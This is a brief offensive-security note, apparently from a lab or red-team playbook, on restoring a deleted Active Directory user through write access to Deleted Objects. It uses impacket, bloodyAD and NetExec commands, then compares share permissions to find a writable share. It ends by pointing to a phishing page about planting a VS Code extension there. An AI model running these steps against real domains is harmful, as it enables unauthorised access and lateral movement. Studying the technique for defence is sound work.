# Restore a deleted AD user

## Find a restorable object

With a domain credential, inspect writable directory objects and deleted users. The observed `bloodyAD` output showed write access to `CN=Deleted Objects` and listed a deleted user whose `lastKnownParent` was an employee OU.

```bash
impacket-getTGT 'DOMAIN/USER:PASSWORD' -dc-ip DC_IP
export KRB5CCNAME="$PWD/USER.ccache"
bloodyAD -H DC_FQDN -d DOMAIN -u USER -k get writable --detail
nxc ldap DC_IP -d DOMAIN -u USER -p 'PASSWORD' -M tombstone
```

Check the deleted object's `sAMAccountName`, `isDeleted`, and `lastKnownParent` before restoring it. The restore command succeeded with Kerberos authentication:

```bash
bloodyAD -H DC_FQDN -d DOMAIN -u USER -k set restore 'DELETED_USER'
```

## Verify what the restored account can access

Query the restored object and validate any credential known for it. In the observed path, the original domain password also authenticated as the restored user. Comparing SMB share permissions revealed a share that the original user could only read but the restored user could write.

```bash
bloodyAD -H DC_FQDN -d DOMAIN -u USER -k get writable --detail
nxc ldap DC_IP -d DOMAIN -u DELETED_USER -p 'KNOWN_PASSWORD'
nxc smb DC_FQDN -u USER -p 'PASSWORD' --shares
nxc smb DC_FQDN -u DELETED_USER -p 'KNOWN_PASSWORD' --shares
```

The writable share carried approved VS Code extension packages; see [VS Code extension package in a writable share](../windows-malware-development/phishing.md#vs-code-extension-package-in-a-writable-share).
